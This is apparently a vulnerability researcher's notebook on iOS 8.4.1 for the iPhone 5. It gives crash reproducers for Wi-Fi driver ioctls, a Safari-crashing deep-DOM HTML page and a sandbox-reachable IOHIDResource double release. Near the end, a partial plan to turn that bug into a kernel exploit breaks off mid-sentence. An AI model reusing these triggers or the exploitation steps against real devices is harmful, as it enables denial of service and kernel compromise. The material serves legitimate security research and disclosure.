# iPhone 5 (iOS 8.4.1) — vulnerability research notes

> **REACHABILITY CORRECTION (2026-11-15).** The stock iOS 8.4.1 app sandbox
> (build 12H321 `container.sb`, obtained and verified in §6) allows only a
> fixed list of `iokit-user-client-class` values. **`IOHIDEventServiceUserClient`
> and `IODARTMapperClient` are not on it.** Every claim below that those bugs
> are "third-party-app reachable" therefore holds only on a jailbroken /
> unsandboxed device, or after a sandbox escape — *not* for a stock
> sandboxed app. The in-kernel code paths themselves are as described and
> have no entitlement check; the sandbox is the gate. §6 lists the classes
> that *are* app-reachable, which is where stock-exploitable work should go.

Device: iPhone5,1 (A6 / s5l8950x), iOS 8.4.1 (12H321), jailbroken (Etason), OpenSSH.
Access: root over USB via usbmuxd + `iproxy 2222 22`, key `~/.ssh/iphone5_ed25519`.

---

## Finding 1 — Kernel NULL dereference in IO80211Family (DoS)

**Summary.** A GET of `APPLE80211_IOC_CACHE_THRESH_BCAST` (selector 67) through the
Apple80211 ioctl multiplexer dereferences a NULL object at `NULL+0x134` and panics the
kernel. Reproducible every time on this device.

**Trigger.**
```
socket(AF_INET, SOCK_DGRAM, 0)
struct apple80211req { char ifname[16]; u32 type; u32 val; u32 len; void *data; };
req = { "awdl0", 67 /* CACHE_THRESH_BCAST */, 0, 4096, buf }
ioctl(fd, 0xc02069c9 /* SIOCGA80211 / _IOWR('i',201,32) */, &req);
```
Requires wifid's Wi-Fi entitlements (`com.apple.wifi.manager-access` /
`com.apple.wlan.authentication`); without them the ioctl returns `EACCES`. We sign the
test binary with wifid's entitlement plist and run it as root.

**Evidence.**
```
panic(cpu N caller ...): kernel abort type 4: fault_type=0x1, fault_addr=0x134
pc: 0x...dd644   lr: 0x...e4ffd   r1: 0x00000000
Panicked task ...: pid X: scan / scan2 / scan3
```
| runtime addr | symbol |
|---|---|
| `pc` | `com.apple.iokit.IO80211Family` + 0x31644 |
| `lr` | `IO80211Family` + 0x38f77 |

The faulting instruction is `ldr.w r0, [r1, #0x134]` (Thumb-2, bytes `d1 f8 34 01`),
followed by a NULL check on the *loaded value* only, not on `r1`. Sibling getters at
+0x31658 read `+0x14`/`+0x18` of the same object — matching `CACHE_THRESH_BCAST` (67)
and `CACHE_THRESH_DIRECT` (68), confirmed against the public `apple80211_ioctl.h`
(43 = DRIVER_VERSION and 51 = COUNTRY_CODE also match the probe's earlier results).

Disassembly of the dispatcher (`IO80211Family+0x38f48`) compares the ioctl command
against `0x802069c8` (SET / selector 200) and `0xc02069c9` (GET / selector 201), then
calls a function pointer from `[[obj]+0x4d8]` / `[[obj]+0x4d4]`; the GET path lands in
the CACHE_THRESH getter with `r1 == NULL`.

**Why it's interesting / limits.**
- Genuine unguarded NULL dereference in Apple's Wi-Fi driver, reached through a
  documented private ioctl.
- It is a **DoS only**: a read at `NULL+0x134`; page 0 is not mappable, so no control
  of PC. No escalation.
- **Reachability is entitlement-gated.** A sandboxed third-party app gets `EACCES`.
  wifid (and other Apple system daemons with the Wi-Fi entitlements) can trigger it.
  So it is a privileged-caller robustness bug, not an app-accessible kernel bug.
- Also observed: on a fresh boot, before the AWDL interface/state exists, *any* AWDL
  selector can hit the same NULL deref (the handler trusts the interface object).

**Reproducer.** `lab/poc/poc67.c` + `lab/poc/build.sh`
(armv7 executable, signed with `lab/artifacts/wifid.ent`).
Panic logs: `lab/panic2..5/Panics/`, original corpus `lab/crashes/Panics/`.

---

## Finding 2 — WebKit/WebCore stack exhaustion via deep DOM (remote DoS)

**Summary.** A web page that builds ~1,800 nested elements and lets WebKit lay it out
exhausts the WebContent stack; `com.apple.WebKit.WebContent` dies with a guard-page
SIGSEGV and Safari reloads it into a crash loop. No user interaction beyond loading
the page.

**Reproducer.**
```html
<!doctype html><html><body><script>
var d=document.body;
for(var i=0;i<1800;i++){var e=document.createElement('div');d.appendChild(e);d=e;}
document.body.offsetHeight;   /* force layout */
</script></body></html>
```
`lab/poc/dom_depth_1800.html`.

**Evidence.**
```
Exception Type:  EXC_BAD_ACCESS (SIGSEGV)
Exception Subtype: KERN_PROTECTION_FAILURE at 0x0007dff0   (stack guard page)
Thread 0 Crashed:
0  WebCore  ...+112932
1  WebCore  ...+254052
2  WebCore  ...+254916   <-- same frame repeats thousands of times
3  WebCore  ...+254916
...
```
Bisection (clean Safari session per run, forced layout):
| nesting | result |
|---|---|
| 1000 | ok |
| 1200 | ok |
| 1500 | ok |
| 1800 | **CRASH** (4–5 WebContent crashes, reload loop) |
| 2000 | **CRASH** |

Static markup alone (same depth, plus a layout-forcing script) did not crash in our
tests; the script-driven `appendChild` path is the reliable trigger.

**Why it's interesting / limits.**
- **Remote and unauthenticated**: any web page can crash Safari/WebContent on
  iOS 8.4.1. Repeated reloads make it a persistent DoS for the tab.
- Also a **DoS only**: unbounded recursion hits the stack guard; no memory corruption
  observed.
- 45 other targeted WebKit/JSC/ICU/canvas/SVG/XHR cases did not crash in this pass.

**Other crash classes (not system bugs).** The five "WebKit" crashes from the old
corpus were actually the `StatusHUD.dylib` tweak null-dereferencing in every injected
process; `rvlpp-1` was a `malloc` heap-corruption abort in a `/var/tmp` test binary;
`tzprobe` was a deliberate SIGILL probe. None are Apple bugs.

---

## What this setup enables

1. **Root + arbitrary entitled code on the device** — armv7 binaries built on modern
   macOS (fake `libSystem.tbd` + Thumb entry fix + `ldid`). Because the jailbreak's
   AMFI accepts ad-hoc entitlements, the test process can operate with wifid's
   authority, which is what unlocks the kernel ioctl attack surface.
2. **Kernel crash triage** — decrypted kernelcache (IMG3 key), `__PRELINK_INFO`
   parsed, so any panic PC maps to `kext + offset`; disassembly identifies the exact
   dereference and call path.
3. **Deterministic crash oracles** — kernel panics (`idevicecrashreport` Panics),
   WebContent crashes with timestamps, and a remote Safari harness (HTTP server +
   reverse SSH tunnel + Safari session reset) for repeatable browser tests.
4. **Reachability testing** — run the same payload as root, as `mobile`, or with a
   chosen entitlement set to separate "real bug" from "privileged caller misuse".
5. **Not enabled**: turning these DoS bugs into RCE; app-accessible reachability for
   the ioctl bug; any vendor fix path (iOS 8.4.1 is EOL and out of the bounty).

## Next steps

- Fuzz the Apple80211 **SET** path (`0x802069c8`) with crafted `len`/`data` for
  copy/parse bugs (each crash costs one reboot; NVRAM/stdout oracle works).
- Try sibling `CACHE_THRESH_DIRECT` (68) and AWDL-specific selectors; test en0 vs awdl0.
- WebKit: try CSS/style-recursion variants and confirm whether the DOM depth crash is
  reachable without the forced-layout read on a real screen.
- Write-ups: two clean DoS advisories (kernel driver + WebKit) with minimal repros.

---

## Reachability test: can an app reach wifid / the Apple80211 SET path?

Test vehicle: **Fruit Ninja Lite** (`com.halfbrick.FruitNinjaLite`), a real App Store
app with a data container (uid 501, sandboxed), instrumented with a MobileSubstrate
dylib.

Results (logged to the app's container; wifid messages from `idevicesyslog`):

```
[uid=501] lookup com.apple.wifi.manager kr=0 port=3587      # Mach lookup ALLOWED
[uid=501] dlopen MobileWiFi.framework -> success
[uid=501] WiFiManagerClientCreate -> non-NULL local object
[uid=501] WiFiManagerClientCopyDevices -> NULL

wifid: WiFi: kern_return_t _wifi_manager_open(...) Client Fruit has no entitlement
Fruit: WiFi: Failed to open connection to WiFi Manager kr=2
```

**Conclusion:** the app sandbox permits the Mach lookup, and the private framework
will hand back a local client object, but **wifid enforces the entitlement** and
refuses the XPC connection (`com.apple.wifi.manager-access`). The Apple80211
ioctl path is also entitlement-gated (`EACCES` without wifid's entitlements).

So a stock sandboxed app cannot reach wifid or the driver. App→kernel through this
surface needs one of:

1. a memory-safety bug in an **entitled** on-device app/daemon that processes
   attacker-controlled input and forwards it to the MobileWiFi / Apple80211 API
   (entitled apps include Preferences, Camera, Maps, Mail, SMS, FaceTime, Siri
   view service, Bridge, ...); or
2. an **entitlement/AMFI bypass** (i.e., a different bug), which is exactly what a
   jailbreak already is.

That is the honest boundary of this path: the kernel bugs we found are real, but
the Wi-Fi manager gate is intact on 8.4.1, so they are not app-reachable as-is.

### Operational note

MobileSubstrate injection of the test dylib was broader than intended and the
device became unresponsive to SSH (usbmuxd still enumerates it). Recovery: force
reboot (Power+Home), and if it wedges again boot with **Volume Up held** to start
MobileSubstrate in safe mode, then remove
`/Library/MobileSubstrate/DynamicLibraries/reach.dylib` and `reach.plist`.

---

## SET-path fuzzing (recommended path, phase 1)

Harness: wifid-entitlement-signed armv7 binary, `ioctl(fd, 0x802069c8, {ifname:"en0", type:N, val, len, data})`.

**Selector acceptance map (len=4, zeroed data):** accepted SETs:
`5, 7, 8, 10, 29, 46, 47, 51, 52, 67, 68, 70, 72, 82, 89, 90, 102, 198, 199`
(19 = POWER, 20 = ASSOCIATE, 22 = DISASSOCIATE skipped on the first pass).
Everything else returned EOPNOTSUPP/EINVAL/IOKit errors.

**Length/pattern fuzz:** 160 tests per accepted selector — lengths
0,1,2,3,4,5,8,15,16,17,24,31,32,33,48,63,64,65,96,127,128,129,255,256,257,
512,1024,4096,65535,65536,0x7fffffff,0xffffffff; data patterns 0x00/0xff/'A'/inc;
NULL data; val 0/1. **No panic, no crash in any selector.**

Notes:
- V1 validates lengths: huge/NULL data gives `EFAULT`/`EINVAL` rather than a fault.
- `SET` really does reach the driver — syslog shows
  `AppleBCMWLANCore::setSCAN_REQ(): [proc]: Scan already in progress (state = 2), refusing additional scan attempt`.
- That is also the blocker: the scan engine stayed in state 2, so the SCAN_REQ
  parser was **never exercised**. Structured scan fuzzing (ssid_len 33/0xffffffff,
  num_channels 65, truncated channel arrays) was refused before parsing.
- `SET 51` (country) returns 0 but does not change GET 51; `SET 67/68` does not
  panic, although GET 67 does (the NULL deref is getter-side).

**Conclusion:** naive SET fuzzing does not yield a memory-safety bug on 8.4.1/V1.
The next step needs a state-idle scan engine and/or reversing `setSCAN_REQ`,
`GAS_START`, `GAS_SET_PEER` to target fields — or a pivot to another app-reachable
kernel surface.

---

## Finding 3 — Kernel OOB read in AppleBCMWLANCore::setSCAN_REQ (deterministic)

**Trigger (single ioctl):**
```
SET (0x802069c8), ifname "en0", type 10 (APPLE80211_IOC_SCAN_REQ)
scan_data: version=1, bss_type=1, ssid_len=0, scan_type=0,
           num_channels = 0xffffffff,
           len = 0x348, one valid channel {version=1, channel=6, flags=0}
```

**Panic:**
```
kernel abort type 4: fault_type=0x1, fault_addr=<kernel heap + offset>
r0: 0xffffffff   r2: <fault addr>   pc: IO80211Family+0x24814
Panicked task ... pid N: scanff
```
Reproduced twice (lab/panic_sf3, lab/panic_ff). PoC: `lab/poc/scanff.c`.

**Root cause (disassembly, IO80211Family +0x24814):**
```
808d0806: ldr  r0, [r6, #0x44]   ; num_channels from the user scan_data
808d0808: cmp  r0, #0
808d080a: beq  ...
808d080c: add.w r2, r6, #0x4c    ; &channels[0]
808d0810: movs r3, #0            ; i = 0
808d0814: ldr  r5, [r2]          ; <-- OOB read of channels[i]
808d0816: cmp  r5, #0xb          ; version check
808d081e: ldr  r5, [r2, #0x4]    ; channel number check
808d0826: adds r3, #1
808d0828: adds r2, #0xc
808d082a: cmp  r3, r0            ; i < num_channels
808d082c: blo  0x808d0814
...
808d08f8: ldr  r2, [r4, #0x184]  ; MAX_CHANNELS (64)
808d0900: cmp  r0, r2            ; <-- bound check happens AFTER the loop
```
The count is only compared against `MAX_CHANNELS` *after* walking the array, so
`num_channels` is used unbounded. Reading past the kernel copy of the scan_data
eventually hits an unmapped page and panics the kernel.

**Impact:** kernel OOB **read** (no write observed) → deterministic panic / DoS.
Entitlement-gated (needs `com.apple.wifi.manager-access`, as with the other
driver bugs). Still a genuine memory-safety bug in V1 on 12H321 — the
post-loop-check ordering is the bug.

**Note:** this contradicts the assumption that V1 has the `num_channels` check
before use; on this build the check is after the loop.

### Follow-ups after Finding 3

- **SET 67/68 on `awdl0` also panics** (NULL+0x134, `IO80211Family+0x356cc`,
  `r1=0`). On `en0` the same SETs are safe — the awdl0 interface has no cache
  object, so both the getter and the setter dereference NULL. One-ioctl DoS:
  `SET type=67, ifname="awdl0", len=4`.
- `BACKGROUND_SCAN` (47) with `num_channels=0xffffffff` does **not** share the
  vulnerable loop — returns 0.
- `RSN_IE` (46): short/lying IE length fields (0x30 0xff with len=2, 0xdd 0xff,
  1024 bytes of 0xdd) — no crash; the handler does not walk the IE on SET.
- `GAS_START` (198): 4-byte offset sweep setting each word to 0xffffffff over a
  0x200-byte payload — no crash.
- `ssid_len` in SCAN_REQ is validated: 32 accepted, 33/64/256/0xffffffff →
  IOKit error.
- SCAN_REQ post-loop path (0x808d0910) only computes `num_channels * dwell_time`
  for a bounds flag; no copy indexed by `num_channels`. The bug is read-only.

**Status:** SET-path hunting found a deterministic kernel OOB read (Finding 3)
and the awdl0 cache NULL derefs. No write primitive yet. Remaining work would be
reversing GAS/AWDL/RSN_IE handlers for count-based copies, or finding an
entitled-app bug for reachability.

### Handler RE (remaining path)

- `AppleBCMWLANCore` (kext @ 0x8091e000) found in the kernelcache; the GAS handler
  is `fcn.8091f94c` ("setGASQuery"). It reads a u16 `query_length` at `[r5+8]`
  and rejects anything `> 0x100` before copying:
  `cmp.w r0, 0x100 / bls` — so GAS is bounded; no OOB found.
- The AWDL setters are thin wrappers over `fcn.808d46c8(obj, SET, selector, payload)`,
  which forwards through a vtable into AppleBCMWLANCore. `setAwdlKey` uses selector
  0xdb = 219 = `APPLE80211_IOC_AWDL_ENCRYPTION_KEYS` and reads a peer MAC at
  payload+0x5c..0x61.
- Selector 219 is **not reachable headless**: every payload size 0..0x400 on both
  en0 and awdl0 returns EINVAL (needs a peer/AWDL key state). AWDL SET selectors
  100–170 with a len=4 payload are likewise rejected, so their struct sizes /
  state have to be satisfied first.
- Driver-level scan (`setSCAN_REQ` in AppleBCMWLANCore) receives the channel array
  after the family-side check `num_channels <= MAX_CHANNELS`; no additional
  count-driven copy was found beyond the read-only loop.

**Bottom line so far:** the family-level OOB read (Finding 3) is real; the
reachable handlers that were analyzed validate their lengths (GAS `<=0x100`,
scan `ssid_len<=32`), and the unvalidated one (`num_channels`) is read-only.
No kernel write primitive yet.

---

## Pivot: app-reachable kernel surface — IOKit user clients

A sandboxed App Store app (Fruit Ninja, uid 501) was instrumented and enumerated
IOServices from inside its own sandbox. **37 user clients open successfully**,
including:

```
IOHDIXController, IOSurfaceRoot, AppleJPEGDriver, SGXDriver543RC2,
AppleKeyStore, AppleCredentialManager, KeyDeliveryIOKit, FairPlayIOKit,
IOPMrootDomain, IOReportHub, IOHIDResource, AppleMobileFileIntegrity,
AppleM2ScalerCSCDriver, AppleVXE380Driver, AppleMobileCLCD, IODARTMapper,
IOAudio2TransformerStream, AppleARMPMUPowerSensor/TempSensor, ...
```

This is a direct **app → kernel** surface: no entitlement needed, same sandbox as a
normal third-party app.

Harness: injectable dylib inside the app that opens a service and calls
`IOConnectCallStructMethod` / `IOConnectCallScalarMethod` with selectors 0..0x30 and
sizes 0..256, logging every call to the app container (fsync).

First target `IOHDIXController`: selectors 0–15 with sizes 0–256 all return
`0xE00002C2` (bad argument) / `0xE00002C7` (unsupported); the call at selector 15,
size 32 blocked the app (needs a per-call timeout / correct method input). No crash.

Next: the user-client method tables have to be reversed (external-method dispatch
arrays in the kexts) to send valid inputs instead of blind structs — or continue
blind fuzzing with timeouts across the other 36 services.

### IOKit sweep (stable host = Preferences.app)

A stable sandboxed host was found (Settings, `prefs:root=WIFI`). The in-app fuzzer
runs in a background thread with a 250ms per-call watchdog and logs to syslog.

Sweep: 12 services opened from Preferences (o=0), selectors 0–0x10, scalar counts
0–2, struct sizes 0–512, 4896 calls. No timeouts, no panic.

Methods that returned **success for arbitrary inputs**:

| Service | selectors | OK count |
|---|---|---|
| **IODARTMapper** | 12, 13, 14 | **990 / 990** |
| AppleKeyStore | 0, 1, 8, 16 | 96 |
| IOPMrootDomain | 3,4,7,8,9,10,12 | 136 |

`IODARTMapper` accepted every combination of scalars
(`0`, `0xffffffffffffffff`, `0x1000`, `0x100000`, `1`, random 64-bit) and structs
(pattern bytes, sizes 0–4096) with `kIOReturnSuccess` — including absurd
address/size pairs. That is the strongest lead so far: `IODARTMapperClient` is the
IOMMU/DART user client, and selectors 12–14 may be map/unmap-style methods. If any
of them creates a DART mapping from attacker-controlled address/size without
validation, `IOConnectMapMemory` on the same client could expose physical/kernel
memory to the app.

Next: reverse `IODARTMapperClient` external methods (strings at
kernelcache 0x4ff9xx, class `IODARTMapperClient`) to identify 12–14, then test a
DART mapping + `IOConnectMapMemory`/read path.

No app→kernel primitive yet, but this is the first surface where the kernel
accepted arbitrary attacker-controlled values with success.

### IODARTMapper follow-up (dynamic)

Opened `IODARTMapper` from Preferences and probed selectors 11–15 with scalar pairs
(0,0), (0x1000,0x1000), (0x100000,0x1000):

- 12 and 14: `kIOReturnSuccess`, **no scalar/struct output**, no side effect.
- 11, 13, 15: 0xE00002D7 / 0xE00002DB / 0xE00002C7.
- `IOConnectMapMemory` types 0–3: `kIOReturnBadArgument` (0xE00002C2).

So the "accepts everything" methods on 12/14 are no-op/set-style paths, not a
mapping primitive reachable with these args. Extracted the kext
(`com.apple.driver.IODARTFamily`, vm 0x80541000, 0xd000) for static analysis:
no symbols, no contiguous IOExternalMethodDispatch table found; the client uses a
switch/older externalMethod style. Next step would be locating that switch in
`__text` (0x80542150–0x805476a4) and reading selectors 12/14 directly.

### IODARTMapperClient: external-method switch found

Kext `com.apple.driver.IODARTFamily` (base 0x80541000, extracted as dart.bin).
The user client's selector dispatch is `fcn 0x80546cc8`:

```asm
80546cd6: sub.w r0, r1, #0xa     ; selector - 10
80546cdc: cmp   r0, #0x4         ; 0..4  => selectors 10,11,12,13,14
80546ce2: tbb   [pc, r0]
```

- selector 10 (case at 0x80546cf6): checks `[args+0x34] == 0x58`, calls vtable
  `[[obj]+0x378]` with `[args+0x30]`.
- selectors 12/13/14 reach code around 0x80546d06: checks `[args+0x30]` /
  `[args+0x38]`, tests a permission byte at `[obj+0x61]`, calls
  `fcn.0x80546bcc` with size 8, then runs an 8-byte-granular copy loop
  (0x80546d88+) with `scalarInput`-derived bounds.

That matches the dynamic result (12/14 return success, no output). Next step is
mapping the `IOExternalMethodArguments` offsets used (+0x30/+0x34/+0x38/+0x3c)
and the loop bounds, then sending a struct that satisfies the copy path and
checking `IOConnectMapMemory` with the right memory type.

Also: **cynject works in substrate safe mode** — injectable dylibs into a running
app via `cynject <pid> <dylib>`, so dynamic work no longer needs a normal reboot.

### IODARTMapperClient: what 12/13/14 actually do

The switch cases call `fcn.0x80546bcc`, which inspects the
`IOExternalMethodArguments` slots at `+0x30/+0x34/+0x38` (dispatch/target/reference
in the iOS 8 layout) and:

- if `reference` (`+0x38`) is non-NULL: looks up an object via vtable `[0x98]`
  (an `IOMemoryDescriptor`), calls `[0x60]` to get its length, stores length at
  `*out1` and a value derived from `args+0x3c` at `*out2`;
- otherwise: stores `args+0x30` / `args+0x34` (NULL for a plain
  `IOConnectCallMethod`) and zero, and the caller bails.

The caller then iterates (`0x80546d88+`), calling vtable `[0x370]`/`[0x340]`/
`[0x35c]` and writing `{length, address}` pairs (8 bytes each) into the output
buffer — that is the DART **mapping/translation** path for a client memory
descriptor.

So the 990/990 "success" was the bail path (dispatch/target/reference are NULL for
our raw calls), not an arbitrary physical-address mapper. To exercise the real
path an app must supply a valid IOMemoryDescriptor reference (e.g. from an
IOSurface), which is exactly the next validation surface: offset/length handling
when mapping a real descriptor.

### Comprehensive IOKit sweep (all reachable user clients)

36 user clients opened from Preferences and fuzzed: selectors 0–0x20, scalar
counts 0–2, struct sizes {0,8,64,256,1024}, four scalar value sets, three byte
patterns. No panic, no crash.

Successes (kr == 0) by service:

```
AppleKeyStore    95   sels 0,1,8,16,20,24,32
IODARTMapper     45   sels 12,13,14
SGXDriver543RC2  15   sels 1,32
IOHIDResource     1   sel 5
```

`CDMAAES` selector 2 blocks (15 timeouts). `IOPMrootDomain` deliberately excluded
(power-state writes, likely cause of the earlier boot hang).

Focused SGX fuzz: selectors 1/32, 4 scalar sets, 11 sizes up to 2 KB, 3 patterns
(1320 calls) — 12 successes, no timeout, no crash. The accepting calls are
bail/no-op paths, not parsed command buffers.

**Status: blind fuzzing of the entire app-reachable IOKit surface is exhausted.**
No app→kernel primitive. Further progress requires per-driver external-method RE
(dispatch tables + structured inputs), which is a multi-week effort.

---

# Breakthrough: AppleJPEGDriver user-client contract cracked (2026-11-14)

## Dispatch envelope (empirically confirmed)

`AppleJPEGDriverUserClient::getTargetAndMethodForIndex` (`0x8075b408`) returns a
24-byte-stride method table at `0x807659b4`. The kernel reads
`{func, flags, count0, count1}` and the flags value is `kIOUCStructIStructO` (3),
so the old-style shim is `shim_io_connect_method_structureI_structureO`:

| sel | function | struct in | struct out | meaning |
|-----|----------|-----------|------------|---------|
| 0 | `0x80759589` | 0 | 0 | no-op |
| 1 | `0x8075b384` → `0x8075a718` | 0x58 | 0x58 | `startDecoder` |
| 2 | `0x8075958d` | 0 | 0 | no-op |
| 3 | `0x8075b3b0` → `0x8075aa40` | 0x58 | 0x58 | `startEncoder` |
| 4 | `0x8075b3dc` → `0x8075ac74` | 0xd8 | 0xd8 | `startEncoderExt` |

`IOConnectCallMethod(conn, sel, NULL, 0, in, 0x58, NULL, 0, out, &0x58)` is the
first envelope that reaches driver code (wrong scalars/sizes → `0xE00002C2`).

## `AppleJPEGDriverIOStruct` (0x58 bytes) — recovered field map

```
+0x00 u32 inSurfaceID          (source: JPEG bitstream for decode, raw pixels for encode)
+0x04 u32 inputSize            (bitstream/buffer size; decode requires >0x100 at HAL)
+0x08 u32 outSurfaceID         (destination IOSurface)
+0x0c u32 field0c              (>=7 for decode; 8 works)
+0x14 u32 pixelsX              (nonzero; unbounded)
+0x18 u32 pixelsY              (nonzero; <=0x10000 for encode)
+0x1c u32 quality              (encode; (v & 0xfffe) < 10)
+0x24 u32 xOffset              (decode requires <0x2000)
+0x28 u32 yOffset              (decode requires <0x2000)
+0x2c u32 submode/rotation     (<=4)
+0x30 u32[4]                  (job+8..0x17: geometry/plane words)
+0x40 u32 hRes                 (encode requires nonzero)
+0x44 u32 vRes                 (encode requires nonzero)
+0x48 u32 outputSize / flags
+0x4c u32 widthOut             (in/out; must equal pixelsX to avoid scale path)
+0x50 u32 heightOut            (in/out; must equal pixelsY)
+0x54 u32 field54
```

`startDecoder` validation (`0x8075a718`): `+4 != 0`, `+0xc >= 7`, `+0x14 != 0`,
`+0x18 != 0`, `+0x4c != 0`, `+0x50 != 0`, `(+0x24 >> 13) == 0`,
`+0x28 < 0x2000`. Failure returns `0xE00002D1`.

## Working decode

Real 64×64 baseline JPEG in a 64×64 `'BGRA'` IOSurface, destination 64×64
IOSurface, struct as above → **kr=0**, destination receives decoded pixels, the
output struct is filled with `+0x4c/+0x50 = 64/64`. Header/body parse and JPEG
hardware are both driven from the app.

## Working encode

Source 64×64 `'BGRA'` surface, destination 64×64 surface → **kr=0** and the
destination surface starts with `FF D8 FF DB ...`: a real JPEG bitstream is
produced in kernel and written to an app-chosen surface. The quality field
(`+0x1c`) changes the DQT, as expected.

## Validation mapped (all currently pass — no primitive yet)

- HAL `doRestOfBufferSetupForDecode_gated` (`0x807596xx`): destination/source
  memory descriptor prepare, `genIOVMSegments`, `bytesPerRow/width` consistency,
  32/4/4096-byte address alignment.
- HAL `startDecoderGated` (`0x8075b6xx`-`0x8075c0xx`): output pixel format,
  minimum stream size, header/body parse, "H1 stomps memory on 420" bail,
  2YUV pre-H4 bail, min dimensions, scale-ratio range, dest luma plane size,
  dest total size, dest chroma plane size, ">15 pixel height padding",
  continuity check.
- Component arrays are bounded: SOF/SOS counts 5/8/255 are rejected with
  `0xE00002D1` (no OOB write).
- `jpeg_huffman_set` (`0x8075ea0c`) and `jpeg_qtbl_set` (`0x8075ea88`) both check
  table index `<= 3` before writing fixed HAL offsets; oversized DQT id is
  ignored, not written OOB.
- Encoder destination is size-bounded: a 512×512 noise source encoded into a
  16 KiB destination surface produced a 16 340-byte truncated JPEG and
  **left nine adjacent 16 KiB surfaces byte-for-byte untouched** (`0x5a`).

## Fuzzing

20 000 mutated JPEG headers (random bytes, random segment lengths, random 4-byte
words) submitted to `startDecoder` from Preferences: no panic, no hang; all
failures were clean `0xE00002D1`.

## IOSurface access control

`IOSurfaceLookup` is process-scoped on 8.4.1: MobileSlideShow saw 176 of its own
surfaces but could not see the Preferences process's 64×64 `'BGRA'` surface
(created and held with a magic header), so there is no cross-process surface
handle to abuse.

## Status

Still **no app→kernel memory-corruption primitive**, but this is the first
app-reachable path that hands attacker-controlled bytes to a kernel JPEG parser
and drives the JPEG DMA engine end-to-end. The remaining work is a focused audit
of the decode/encode HAL setup (`0x8075d4b0`, `0x8075d580`, `0x8075b6xx`) for
plane/scale/offset arithmetic that can be made inconsistent with the DMA
programming, plus hardware-assisted overread/overwrite tests.

## Continued: planar output, geometry lies, scaled 420v

- **Bi-planar decode works.** A `420v` (`0x34323076`) IOSurface with an
  `IOSurfacePlaneInfo` array (plane 0 = Y, plane 1 = CbCr) decodes a 64×64
  baseline JPEG with `kr = 0`; the luma and chroma planes are both written.
- **IOSurface validates plane geometry.** Claimed plane sizes/offsets that do
  not fit are rejected by the kernel:
  - plane[1] base 0x1000 / 0x0 → "overlaps with previous plane"
  - plane[1] image data doesn't fit → create fails
  - plane[0] size zero → create fails
  - plane[1] required size exceeds 32-bit limit → create fails
  A plane placed 1 MiB away *is* accepted, and the total allocation grows to
  cover it (alloc = 0x101000), so the driver's plane base/size checks stay
  consistent with the real mapping.
- **Odd/unaligned output dimensions are rejected before hardware.** 63, 65, 127,
  129, 31, 33, 17, 9, 7 all return `0xE00002C2`; 16 returns the usual body
  corruption code. So the chroma-plane `ceil(W/2)` rounding path is not
  reachable with mismatched geometry.
- **Scaled bi-planar decode is clean.** 128→64, 256→64, 512→64, 128→32, 256→32
  and 64→32 all return `kr = 0` into a correctly-sized 2-plane `420v` surface.
- **Structural parser fuzz.** 8,000 permutations of the marker stream
  (duplicated/reordered APP/SOF/DQT/DHT/DRI/SOS segments, 1–3 scans) produced no
  panic; 15 accidental near-valid permutations decoded successfully.
- **Cross-process surfaces are not reachable.** A probe injected into
  MobileSlideShow enumerated its own 176 surfaces but could not see the
  Preferences process's magic surface.

Device left clean (no test dylibs, no kernel panic logs). Remaining untested
path: the async completion port (`registerNotificationPort` / the port argument
in `AppleJPEGDriver::startDecoder`) and the `2vuy`/`yuvs` packed output paths.

## Continued: notification port, open type, extreme dimensions

- **Notification port path is inert.** `IOConnectSetNotificationPort(conn, 0, port,
  refcon)` returns 0 but does not take a send-right reference (user send refs stay
  at 1) and `startDecoder` sends no async completion (mach_msg times out with
  `0x10004003`). After `IOServiceClose` the connection returns
  `0x10000003`; no port-lifetime issue surfaced.
- **`IOServiceOpen` type is ignored.** Types 0–15 all open and expose the same
  five selectors; with an invalid source surface id, selectors 1 and 3 return
  `0xE00002CC` (`kIOReturnNotOpen` from the surface lookup), 0/2 are no-ops.
- **Extreme dimensions are safe.** Real JPEGs at 8192×8, 16384×8, 8192×64,
  16384×64, 32768×8, 32768×32 decode with `kr = 0` into correctly-sized BGRA and
  bi-planar 420v surfaces (up to 4 MiB). 65535-wide is rejected with
  `0xE00002C2`; 65535-tall with the body-corruption code. The 16-bit boundary
  does not panic or mis-program the DMA.

---

# NEW LEAD: app-reachable kernel UAF in IOHIDResourceDeviceUserClient

## Interface (recovered from IOHIDFamily, 0x806ae000, size 0x26000)

`IOHIDResourceDeviceUserClient::getTargetAndMethodForIndex` returns the method
table at `0x806c9200` (20-byte `IOExternalMethodDispatch` entries):

| sel | function | scalars in | struct in | meaning |
|-----|----------|-----------|-----------|---------|
| 0 | `0x806c2428` | 1 | variable | `createAndStartDevice(properties)` |
| 1 | `0x806c1ebc` | 0 | 0 | close/teardown |
| 2 | `0x806c2570` | 1 | variable | report/event post (async port aware) |
| 3 | `0x806c2940` | 2 | variable | report/event get |

Selector 0 unserializes the variable structure as an OS plist and calls
`createAndStartDevice`; it expects the standard IOHIDDevice property keys
(`ReportDescriptor` as data, `PrimaryUsagePage`, `PrimaryUsage`, `VendorID`,
`ProductID`, `Transport`, ...). With `scalarInput[0] == 0` it takes the create
path; nonzero skips creation.

## Confirmed capability: virtual HID device creation from a sandboxed app

Opening `IOHIDResource` and calling selector 0 with an XML plist containing a
47-byte boot-keyboard report descriptor returns `kr = 0`. The kernel parses the
attacker report descriptor and creates/starts a virtual HID device.

## Bug: close() leaves a dangling device pointer → kernel panic

Reproducer (Preferences, no entitlements):
1. `IOServiceOpen(IOHIDResource, task, 0, &conn)`
2. `IOConnectCallMethod(conn, 0, scalars={0}, 1, plist, len, ...)` → 0
3. `IOConnectCallMethod(conn, 1, NULL, 0, NULL, 0, ...)` → 0
4. Within ~0.5–3 s the kernel panics.

Three observed signatures, all in the teardown path:

1. `sleh_abort: prefetch abort`, `lr = 0x9eac20fd` → `0x806c20fd`, jumping to a
   heap/garbage address (`0xb75ff510`, `0xb1140c30`) — the `release()` indirect
   call on the object at `[this+0x80]`.
2. Same call site, `pc = 0x9c` — freed object's vtable slot (+0x14) is garbage.
3. `kernel abort type 4`, `fault_addr = 0x70`, `pc = 0x80abddee` (main kernel) —
   NULL+0x70 deref in the HID device/event teardown.

Root cause (static): the selector-1 handler (`0x806c1ebc`) does
`[this+0x80]->release()` but never clears `[this+0x80]`. The user client's free
path (`0x806c20c8`) releases `[this+0x78/0x7c/0x80/0x84/0x88/0x90]` again, so the
device object is released twice; the HID device teardown drives the client free
asynchronously, which is why the crash lands after close().

## Exploitation plan (next)

1. Determine which allocation is freed and its zone size, and whether the second
   release can be made synchronous (repeated selector 1, or `IOServiceClose`
   immediately after selector 1).
2. Reclaim the freed IOHIDDevice slot with attacker-controlled bytes from the
